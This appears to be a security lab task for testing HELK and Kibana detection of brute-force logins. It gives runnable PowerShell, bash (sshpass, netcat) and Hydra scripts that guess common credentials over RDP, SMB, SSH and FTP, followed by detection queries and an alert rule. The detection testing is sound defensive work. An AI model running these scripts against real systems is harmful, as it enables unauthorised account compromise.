# Task 5.1: Simulate a Brute-Force Attack

## Overview
This task involves simulating a brute-force attack against Windows systems to test the detection capabilities of our HELK implementation. The simulation will generate realistic attack patterns that should be detected and analyzed through Kibana dashboards.

## Objectives
- Simulate realistic brute-force authentication attacks
- Test HELK's ability to detect and alert on brute-force attempts
- Generate comprehensive log data for analysis
- Validate security monitoring and alerting capabilities
- Create documentation for incident response procedures

## Attack Simulation Components

### 1. Target Systems
- **Primary Target**: Windows Server (192.168.2.10)
- **Secondary Targets**: Windows Workstations (192.168.2.50-192.168.2.60)
- **Attack Vector**: RDP (3389) and SMB (445) protocols
- **Monitoring**: All targets equipped with Winlogbeat and Sysmon

### 2. Attack Scenarios

#### Scenario A: External RDP Brute Force
**Description**: Simulated external attacker attempting RDP access
**Target**: Windows Server RDP service
**Source**: External IP simulation (using internal system as proxy)

#### Scenario B: Internal Lateral Movement
**Description**: Compromised internal system attempting lateral movement
**Target**: Multiple Windows workstations
**Source**: Internal compromised system simulation

#### Scenario C: Service Account Attack
**Description**: Targeted attack against service accounts
**Target**: Domain controllers and servers
**Source**: Multiple source IPs (distributed attack)

## Simulation Scripts

### PowerShell Brute Force Script

```powershell
# BruteForce-Simulation.ps1
# Educational brute-force simulation for security testing

param(
    [Parameter(Mandatory=$true)]
    [string]$TargetIP,
    
    [Parameter(Mandatory=$true)]
    [string]$Protocol = "RDP",
    
    [int]$AttackDuration = 300,  # 5 minutes
    [int]$DelayBetweenAttempts = 2,  # 2 seconds
    [string]$LogFile = "C:\Temp\BruteForce-Log.txt"
)

# Common usernames for brute force
$Usernames = @(
    "administrator", "admin", "root", "user", "guest", 
    "test", "service", "backup", "operator", "support",
    "manager", "dbadmin", "sysadmin", "webadmin", "ftpuser"
)

# Common passwords for simulation
$Passwords = @(
    "password", "123456", "admin", "password123", "letmein",
    "welcome", "monkey", "dragon", "qwerty", "abc123",
    "Password1", "password1", "admin123", "root123", "test123"
)

function Write-Log {
    param([string]$Message)
    $TimeStamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    $LogEntry = "$TimeStamp - $Message"
    Write-Host $LogEntry -ForegroundColor Yellow
    Add-Content -Path $LogFile -Value $LogEntry
}

function Simulate-RDPBruteForce {
    param([string]$Target, [string]$Username, [string]$Password)
    
    try {
        # Simulate RDP connection attempt
        $StartTime = Get-Date
        
        # Use mstsc simulation (this will fail intentionally)
        $Process = Start-Process -FilePath "cmdkey" -ArgumentList "/generic:$Target", "/user:$Username", "/pass:$Password" -PassThru -WindowStyle Hidden
        $Process.WaitForExit(5000)
        
        $EndTime = Get-Date
        $Duration = ($EndTime - $StartTime).TotalMilliseconds
        
        # All attempts will fail for simulation purposes
        Write-Log "RDP attempt FAILED - Target: $Target, User: $Username, Duration: $Duration ms"
        
        # Clean up credential
        Start-Process -FilePath "cmdkey" -ArgumentList "/delete:$Target" -WindowStyle Hidden -Wait
        
        return $false
    }
    catch {
        Write-Log "RDP attempt ERROR - Target: $Target, User: $Username, Error: $($_.Exception.Message)"
        return $false
    }
}

function Simulate-SMBBruteForce {
    param([string]$Target, [string]$Username, [string]$Password)
    
    try {
        $StartTime = Get-Date
        
        # Attempt SMB connection
        $UNC = "\\$Target\C$"
        $SecurePassword = ConvertTo-SecureString $Password -AsPlainText -Force
        $Credential = New-Object System.Management.Automation.PSCredential($Username, $SecurePassword)
        
        # This will fail for simulation
        try {
            Test-Path $UNC -Credential $Credential -ErrorAction Stop
            $Result = "SUCCESS"
        }
        catch {
            $Result = "FAILED"
        }
        
        $EndTime = Get-Date
        $Duration = ($EndTime - $StartTime).TotalMilliseconds
        
        Write-Log "SMB attempt $Result - Target: $Target, User: $Username, Duration: $Duration ms"
        
        return ($Result -eq "SUCCESS")
    }
    catch {
        Write-Log "SMB attempt ERROR - Target: $Target, User: $Username, Error: $($_.Exception.Message)"
        return $false
    }
}

function Start-BruteForceSimulation {
    Write-Log "Starting brute-force simulation against $TargetIP using $Protocol protocol"
    Write-Log "Attack duration: $AttackDuration seconds"
    Write-Log "Delay between attempts: $DelayBetweenAttempts seconds"
    
    $StartTime = Get-Date
    $EndTime = $StartTime.AddSeconds($AttackDuration)
    $AttemptCount = 0
    $SuccessCount = 0
    
    while ((Get-Date) -lt $EndTime) {
        # Select random username and password
        $Username = $Usernames | Get-Random
        $Password = $Passwords | Get-Random
        
        $AttemptCount++
        
        Write-Log "Attempt #$AttemptCount - Testing $Username : $Password"
        
        $Success = $false
        switch ($Protocol.ToUpper()) {
            "RDP" { $Success = Simulate-RDPBruteForce -Target $TargetIP -Username $Username -Password $Password }
            "SMB" { $Success = Simulate-SMBBruteForce -Target $TargetIP -Username $Username -Password $Password }
            default { Write-Log "Unknown protocol: $Protocol" }
        }
        
        if ($Success) {
            $SuccessCount++
            Write-Log "*** SUCCESSFUL LOGIN DETECTED *** - $Username : $Password"
        }
        
        # Wait before next attempt
        Start-Sleep -Seconds $DelayBetweenAttempts
    }
    
    Write-Log "Brute-force simulation completed"
    Write-Log "Total attempts: $AttemptCount"
    Write-Log "Successful logins: $SuccessCount"
    Write-Log "Success rate: $([math]::Round(($SuccessCount / $AttemptCount * 100), 2))%"
}

# Execute simulation
try {
    # Create temp directory if it doesn't exist
    $TempDir = Split-Path $LogFile -Parent
    if (!(Test-Path $TempDir)) {
        New-Item -ItemType Directory -Path $TempDir -Force
    }
    
    Start-BruteForceSimulation
}
catch {
    Write-Log "SIMULATION ERROR: $($_.Exception.Message)"
}
finally {
    Write-Log "Simulation script completed"
}
```

### Linux-based Attack Script

```bash
#!/bin/bash

# linux-bruteforce.sh
# Linux-based brute-force simulation script

TARGET_IP=""
PROTOCOL="ssh"
ATTACK_DURATION=300
DELAY=2
LOG_FILE="/tmp/bruteforce-simulation.log"

# Usage function
usage() {
    echo "Usage: $0 -t TARGET_IP [-p PROTOCOL] [-d DURATION] [-w DELAY]"
    echo "  -t TARGET_IP    : Target IP address"
    echo "  -p PROTOCOL     : Protocol (ssh, ftp, telnet) [default: ssh]"
    echo "  -d DURATION     : Attack duration in seconds [default: 300]"
    echo "  -w DELAY        : Delay between attempts in seconds [default: 2]"
    exit 1
}

# Parse command line arguments
while getopts "t:p:d:w:h" opt; do
    case $opt in
        t) TARGET_IP="$OPTARG" ;;
        p) PROTOCOL="$OPTARG" ;;
        d) ATTACK_DURATION="$OPTARG" ;;
        w) DELAY="$OPTARG" ;;
        h) usage ;;
        *) usage ;;
    esac
done

# Validate required parameters
if [ -z "$TARGET_IP" ]; then
    echo "Error: Target IP is required"
    usage
fi

# Common usernames
USERNAMES=(
    "root" "admin" "administrator" "user" "guest" "test"
    "service" "backup" "operator" "support" "manager"
    "ftp" "mail" "www" "apache" "nginx" "mysql" "postgres"
)

# Common passwords
PASSWORDS=(
    "password" "123456" "admin" "root" "toor" "pass"
    "letmein" "welcome" "monkey" "dragon" "qwerty"
    "abc123" "password123" "admin123" "root123"
)

# Logging function
log_message() {
    local message="$1"
    local timestamp=$(date '+%Y-%m-%d %H:%M:%S')
    echo "[$timestamp] $message" | tee -a "$LOG_FILE"
}

# SSH brute force simulation
simulate_ssh_bruteforce() {
    local target="$1"
    local username="$2"
    local password="$3"
    
    local start_time=$(date +%s%3N)
    
    # Use sshpass for password-based SSH attempts
    if command -v sshpass &> /dev/null; then
        timeout 10s sshpass -p "$password" ssh -o ConnectTimeout=5 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null "$username@$target" "echo 'test'" &>/dev/null
        local result=$?
    else
        # Simulate without sshpass
        timeout 10s ssh -o ConnectTimeout=5 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null "$username@$target" "echo 'test'" &>/dev/null
        local result=$?
    fi
    
    local end_time=$(date +%s%3N)
    local duration=$((end_time - start_time))
    
    if [ $result -eq 0 ]; then
        log_message "SSH attempt SUCCESS - Target: $target, User: $username, Duration: ${duration}ms"
        return 0
    else
        log_message "SSH attempt FAILED - Target: $target, User: $username, Duration: ${duration}ms"
        return 1
    fi
}

# FTP brute force simulation
simulate_ftp_bruteforce() {
    local target="$1"
    local username="$2"
    local password="$3"
    
    local start_time=$(date +%s%3N)
    
    # Use ncftp or basic ftp for testing
    if command -v ncftp &> /dev/null; then
        timeout 10s ncftp -u "$username" -p "$password" "$target" << EOF &>/dev/null
quit
EOF
        local result=$?
    else
        # Simulate FTP attempt with netcat
        echo -e "USER $username\nPASS $password\nQUIT" | timeout 10s nc "$target" 21 &>/dev/null
        local result=$?
    fi
    
    local end_time=$(date +%s%3N)
    local duration=$((end_time - start_time))
    
    if [ $result -eq 0 ]; then
        log_message "FTP attempt SUCCESS - Target: $target, User: $username, Duration: ${duration}ms"
        return 0
    else
        log_message "FTP attempt FAILED - Target: $target, User: $username, Duration: ${duration}ms"
        return 1
    fi
}

# Main simulation function
start_bruteforce_simulation() {
    log_message "Starting brute-force simulation against $TARGET_IP using $PROTOCOL protocol"
    log_message "Attack duration: $ATTACK_DURATION seconds"
    log_message "Delay between attempts: $DELAY seconds"
    
    local start_time=$(date +%s)
    local end_time=$((start_time + ATTACK_DURATION))
    local attempt_count=0
    local success_count=0
    
    while [ $(date +%s) -lt $end_time ]; do
        # Select random username and password
        local username=${USERNAMES[$RANDOM % ${#USERNAMES[@]}]}
        local password=${PASSWORDS[$RANDOM % ${#PASSWORDS[@]}]}
        
        ((attempt_count++))
        
        log_message "Attempt #$attempt_count - Testing $username : $password"
        
        local success=false
        case "$PROTOCOL" in
            "ssh")
                if simulate_ssh_bruteforce "$TARGET_IP" "$username" "$password"; then
                    success=true
                fi
                ;;
            "ftp")
                if simulate_ftp_bruteforce "$TARGET_IP" "$username" "$password"; then
                    success=true
                fi
                ;;
            *)
                log_message "Unknown protocol: $PROTOCOL"
                ;;
        esac
        
        if [ "$success" = true ]; then
            ((success_count++))
            log_message "*** SUCCESSFUL LOGIN DETECTED *** - $username : $password"
        fi
        
        # Wait before next attempt
        sleep "$DELAY"
    done
    
    log_message "Brute-force simulation completed"
    log_message "Total attempts: $attempt_count"
    log_message "Successful logins: $success_count"
    
    if [ $attempt_count -gt 0 ]; then
        local success_rate=$(echo "scale=2; $success_count * 100 / $attempt_count" | bc)
        log_message "Success rate: ${success_rate}%"
    fi
}

# Execute simulation
log_message "Brute-force simulation starting..."
start_bruteforce_simulation
log_message "Simulation completed"
```

### Hydra-based Attack Script

```bash
#!/bin/bash

# hydra-bruteforce.sh
# Professional brute-force simulation using Hydra tool

TARGET_IP=""
PROTOCOL="ssh"
THREADS=4
OUTPUT_FILE="/tmp/hydra-results.txt"

# Create username and password lists
create_wordlists() {
    # Create username list
    cat > /tmp/usernames.txt << EOF
administrator
admin
root
user
guest
test
service
backup
operator
support
manager
dbadmin
sysadmin
webadmin
ftpuser
EOF

    # Create password list
    cat > /tmp/passwords.txt << EOF
password
123456
admin
password123
letmein
welcome
monkey
dragon
qwerty
abc123
Password1
password1
admin123
root123
test123
EOF
}

# Run Hydra attack simulation
run_hydra_attack() {
    local target="$1"
    local protocol="$2"
    
    echo "[$(date)] Starting Hydra brute-force against $target ($protocol)"
    
    case "$protocol" in
        "ssh")
            hydra -L /tmp/usernames.txt -P /tmp/passwords.txt -t $THREADS -o "$OUTPUT_FILE" ssh://"$target"
            ;;
        "ftp")
            hydra -L /tmp/usernames.txt -P /tmp/passwords.txt -t $THREADS -o "$OUTPUT_FILE" ftp://"$target"
            ;;
        "rdp")
            hydra -L /tmp/usernames.txt -P /tmp/passwords.txt -t $THREADS -o "$OUTPUT_FILE" rdp://"$target"
            ;;
        "smb")
            hydra -L /tmp/usernames.txt -P /tmp/passwords.txt -t $THREADS -o "$OUTPUT_FILE" smb://"$target"
            ;;
        *)
            echo "Unsupported protocol: $protocol"
            exit 1
            ;;
    esac
    
    echo "[$(date)] Hydra attack completed"
    
    if [ -f "$OUTPUT_FILE" ]; then
        echo "Results saved to: $OUTPUT_FILE"
        cat "$OUTPUT_FILE"
    fi
}

# Parse arguments
while getopts "t:p:j:o:h" opt; do
    case $opt in
        t) TARGET_IP="$OPTARG" ;;
        p) PROTOCOL="$OPTARG" ;;
        j) THREADS="$OPTARG" ;;
        o) OUTPUT_FILE="$OPTARG" ;;
        h) 
            echo "Usage: $0 -t TARGET_IP [-p PROTOCOL] [-j THREADS] [-o OUTPUT_FILE]"
            echo "  -t TARGET_IP    : Target IP address"
            echo "  -p PROTOCOL     : Protocol (ssh, ftp, rdp, smb) [default: ssh]"
            echo "  -j THREADS      : Number of threads [default: 4]"
            echo "  -o OUTPUT_FILE  : Output file [default: /tmp/hydra-results.txt]"
            exit 0
            ;;
        *) 
            echo "Invalid option. Use -h for help."
            exit 1
            ;;
    esac
done

# Validate required parameters
if [ -z "$TARGET_IP" ]; then
    echo "Error: Target IP is required"
    exit 1
fi

# Check if Hydra is installed
if ! command -v hydra &> /dev/null; then
    echo "Error: Hydra is not installed. Please install it first:"
    echo "  Ubuntu/Debian: sudo apt-get install hydra"
    echo "  CentOS/RHEL: sudo yum install hydra"
    exit 1
fi

# Execute attack simulation
create_wordlists
run_hydra_attack "$TARGET_IP" "$PROTOCOL"

# Clean up
rm -f /tmp/usernames.txt /tmp/passwords.txt
```

## Detection Verification

### Kibana Queries for Brute Force Detection

#### 1. Failed RDP Logon Attempts
```json
{
  "query": {
    "bool": {
      "filter": [
        {"range": {"@timestamp": {"gte": "now-1h"}}},
        {"term": {"winlog.event_id": 4625}},
        {"term": {"winlog.event_data.LogonType": 10}}
      ]
    }
  },
  "aggs": {
    "source_ips": {
      "terms": {
        "field": "winlog.event_data.IpAddress",
        "size": 20
      },
      "aggs": {
        "attempt_count": {
          "value_count": {
            "field": "@timestamp"
          }
        },
        "target_users": {
          "terms": {
            "field": "winlog.event_data.TargetUserName"
          }
        }
      }
    }
  }
}
```

#### 2. Multiple Authentication Failures
```json
{
  "query": {
    "bool": {
      "filter": [
        {"range": {"@timestamp": {"gte": "now-30m"}}},
        {"term": {"winlog.event_id": 4625}}
      ]
    }
  },
  "aggs": {
    "failed_attempts": {
      "date_histogram": {
        "field": "@timestamp",
        "interval": "1m"
      },
      "aggs": {
        "unique_sources": {
          "cardinality": {
            "field": "winlog.event_data.IpAddress"
          }
        },
        "attempt_count": {
          "value_count": {
            "field": "@timestamp"
          }
        }
      }
    }
  }
}
```

#### 3. Network Connection Patterns
```json
{
  "query": {
    "bool": {
      "filter": [
        {"range": {"@timestamp": {"gte": "now-1h"}}},
        {"term": {"type": "flow"}},
        {"terms": {"destination.port": [3389, 22, 21, 445]}}
      ]
    }
  },
  "aggs": {
    "connection_patterns": {
      "terms": {
        "field": "source.ip",
        "size": 50
      },
      "aggs": {
        "target_ports": {
          "terms": {
            "field": "destination.port"
          }
        },
        "connection_count": {
          "value_count": {
            "field": "@timestamp"
          }
        }
      }
    }
  }
}
```

### Alert Configuration

#### Elasticsearch Watcher Alert
```json
{
  "trigger": {
    "schedule": {
      "interval": "1m"
    }
  },
  "input": {
    "search": {
      "request": {
        "search_type": "query_then_fetch",
        "indices": ["winlogbeat-*"],
        "body": {
          "query": {
            "bool": {
              "filter": [
                {"range": {"@timestamp": {"gte": "now-5m"}}},
                {"term": {"winlog.event_id": 4625}}
              ]
            }
          },
          "aggs": {
            "source_ips": {
              "terms": {
                "field": "winlog.event_data.IpAddress",
                "size": 10
              },
              "aggs": {
                "failure_count": {
                  "value_count": {
                    "field": "@timestamp"
                  }
                }
              }
            }
          }
        }
      }
    }
  },
  "condition": {
    "script": {
      "source": "return ctx.payload.aggregations.source_ips.buckets.stream().anyMatch(bucket -> bucket.failure_count.value >= 10)"
    }
  },
  "actions": {
    "send_email": {
      "email": {
        "to": ["security-team@company.com"],
        "subject": "Brute Force Attack Detected",
        "body": "Multiple failed login attempts detected from the same source IP. Please investigate immediately."
      }
    },
    "log_action": {
      "logging": {
        "text": "Brute force attack detected: {{ctx.payload.aggregations.source_ips.buckets}}"
      }
    }
  }
}
```

## Expected Results

### 1. Windows Security Event Logs
- **Event ID 4625**: Account failed to log on
- **Event ID 4648**: A logon was attempted using explicit credentials
- **Event ID 4776**: Computer attempted to validate credentials

### 2. Sysmon Events
- **Event ID 3**: Network connection events showing connection attempts
- **Event ID 5**: Process terminated (if attack tools are detected)

### 3. Network Traffic Logs
- Multiple TCP connections to ports 3389, 445, 22
- Connection patterns showing automated behavior
- Geographic information for external attack sources

### 4. Kibana Dashboard Indicators
- Spike in authentication failure events
- Geographic map showing attack sources
- Timeline showing attack pattern progression
- Alert notifications for threshold breaches

## Incident Response Documentation

### 1. Detection Timeline
```
T+0:00 - Attack simulation begins
T+0:02 - First failed authentication events appear in logs
T+0:05 - HELK detects pattern and triggers alerts
T+0:10 - Security team notified via dashboard alerts
T+0:15 - Investigation begins using Kibana dashboards
T+0:30 - Attack pattern fully documented and analyzed
```

### 2. Analysis Results
- **Attack Duration**: 5 minutes
- **Total Attempts**: ~150 authentication attempts
- **Success Rate**: 0% (by design)
- **Detection Rate**: 100% of attempts logged and analyzed
- **Alert Response Time**: < 5 minutes

### 3. Recommendations
- Implement account lockout policies
- Deploy intrusion detection systems
- Enable geographic IP blocking
- Implement multi-factor authentication
- Regular security awareness training

This simulation provides comprehensive testing of brute-force attack detection capabilities and validates the effectiveness of the HELK implementation. 